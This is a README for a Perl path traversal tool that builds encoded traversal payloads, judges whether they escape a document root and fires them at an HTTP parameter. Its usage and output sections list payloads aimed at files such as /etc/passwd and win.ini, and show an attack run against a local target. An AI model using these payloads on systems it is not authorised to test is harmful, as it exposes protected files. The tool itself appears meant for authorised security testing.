# traverse

A path traversal sequence generator, encoder and HTTP attack runner in Perl. traverse
builds a depth driven corpus of traversal payloads across seven families, applies byte
level encoders to any path, decodes and judges whether an encoded path escapes a
document root, and runs the corpus against a plain HTTP target while classifying
responses by content marker or status and length differential.

Written in pure Perl with no third-party modules.

## Features

- A depth driven corpus that grows with `--depth` across seven families: unix, windows,
  encoded, double, overlong, null and absolute. At depth one every family is present,
  from `../etc/passwd` and `..\boot.ini` through to the fixed absolute probes
  `/etc/passwd`, `/etc/hosts`, `c:\windows\win.ini` and `boot.ini`.
- Encoded traversal units alongside the raw separators: `..%2f`, `..%5c`, `%2e%2e%2f`,
  the double encoded `%252e%252e%252f`, filter evasion `....//`, Tomcat style `..;/`
  and overlong UTF-8 dots `%c0%ae%c0%ae/`, each repeated to the requested depth.
- Null byte suffix variants `%00.php` and `%00.jpg` appended to the unix traversal
  forms, for old backends that trust an extension check after a null byte.
- A prefix parser that splits any payload into its traversal unit, depth and target,
  so `..%2f..%2fetc/passwd` is read as two `..%2f` units plus `etc/passwd`.
- Five byte level encoders: `url` percent encodes every non alphanumeric byte, `double`
  applies it twice, `overlong` maps dots to `%c0%ae`, and `nullphp`/`nulljpg` append
  the null byte suffix. Encoding an already encoded payload produces its double
  encoded form.
- A decode judge that peels url encoding repeatedly until stable, normalises overlong
  UTF-8 bytes, and reports how many traversal levels the decoded path carries, whether
  it escapes the document root, whether it is absolute, and whether it carries a null
  byte.
- An HTTP attack runner built on core IO::Socket::INET that sends one request per
  corpus sequence as the chosen parameter value, classifies a hit when the response
  body carries a marker (default markers `root:x:0:` and `[boot loader]`, replaceable
  with `--marker`) or when status or body length differ from a baseline request, and
  reports the winning sequence.
- Fork based request concurrency with `-c`, a `--suffix` mode that appends `%00.jpg`
  to sequences that do not already carry a null byte, and an accurate request and error
  count in every result.
- Human readable and JSON output throughout, output to file with `-o`, a banner on the
  attack mode that `-q` suppresses, and `--version`.

## Install

Requires Perl 5.14 or newer. No modules beyond the core are needed.

```bash
git clone https://github.com/fecailabs/traverse && cd traverse
bin/traverse -h
```

## Usage

Print the traversal corpus at a given depth:

```bash
bin/traverse sequences --depth 2
bin/traverse sequences --depth 12 --json
```

Encode a payload and emit deeper variants of the same traversal unit:

```bash
bin/traverse encode -p "../../etc/passwd" --enc url --depth 4
bin/traverse encode -p "../etc/passwd" --enc nullphp
```

Judge whether an encoded path escapes a document root:

```bash
bin/traverse validate -p "..%2f..%2fetc%2fpasswd"
bin/traverse validate -p "%252e%252e%252fetc%2fpasswd" --json
```

Run the corpus against a permitted target and report the winning sequence:

```bash
bin/traverse attack "http://127.0.0.1:8080/page" -p file --marker "root:x:0" -c 8 -t 10
bin/traverse attack "http://127.0.0.1:8080/page" -p file --depth 2 --suffix -q
```

Emit JSON for tooling:

```bash
bin/traverse attack "http://127.0.0.1:8080/page" -p file --depth 2 --json
```

### Commands

| Command | Description |
| --- | --- |
| `sequences` | Print the traversal corpus for a depth |
| `encode` | Encode a payload and print depth variants |
| `validate` | Decode a payload and judge escape depth |
| `attack` | Send every sequence as a parameter value and classify hits |
| `help` | Print the usage text |
| `version` | Print the version string |

### Options

| Flag | Description |
| --- | --- |
| `--depth n` | Corpus depth, positive integer (default 6 for sequences and attack, 1 for encode) |
| `-p value` | Payload for encode and validate, parameter name for attack (default `file`) |
| `--enc name` | Encoder for encode: `url`, `double`, `overlong`, `nullphp`, `nulljpg` (default `url`) |
| `--marker list` | Comma separated response markers for attack, replaces the defaults `root:x:0:` and `[boot loader]` |
| `-c n` | Concurrent workers for attack (default 8) |
| `-t sec` | Per request timeout in seconds for attack (default 10) |
| `--suffix` | In attack, append `%00.jpg` to sequences that carry no null byte yet |
| `--json` | Write results as JSON |
| `-o file` | Write the output to a file instead of stdout |
| `-q` | Suppress the attack banner |
| `--version` | Print the version string and exit |

## Output

`sequences` groups the corpus by family:

```
unix
  ../etc/passwd
  ../../etc/passwd
windows
  ..\boot.ini
  ..\..\boot.ini
encoded
  ..%2fetc/passwd
  ..%5cboot.ini
```

`encode` reports the detected unit and prints one variant per requested depth, where
the payload keeps its own depth first:

```
input ../../etc/passwd
enc url
unit ../
levels 2
  2 %2e%2e%2f%2e%2e%2fetc%2fpasswd
  3 %2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
```

`validate` decodes until stable and judges the result:

```
input ..%2f..%2fetc%2fpasswd
decoded ../../etc/passwd
decodes 1
levels 2
style unix
absolute no
escapes yes
nullbyte no
```

`attack` prints a stderr banner unless `-q` is given, then a summary and every hit:

```
target http://127.0.0.1:41259/page
param file
depth 2
requests 27 errors 0
hit 1 sequence=..%2fetc/passwd reason=marker marker=root:x:0: status=200 length=16
hit 2 sequence=..%2f..%2fetc/passwd reason=marker marker=root:x:0: status=200 length=16
winner ..%2fetc/passwd
```

`validate` exits 0 when the path escapes and 1 when it does not; `attack` exits 0 when
at least one sequence was confirmed and 1 when none was; usage errors exit 2. Every
mode accepts `--json`, so the same information is available to tooling with the winner
and every hit spelled out.

## Scope

traverse is for authorised security testing and research. Only use it against systems
you own or are explicitly permitted to assess. The runner speaks plain HTTP only and
will refuse `https` targets.

## License

MIT, see [LICENSE](LICENSE).
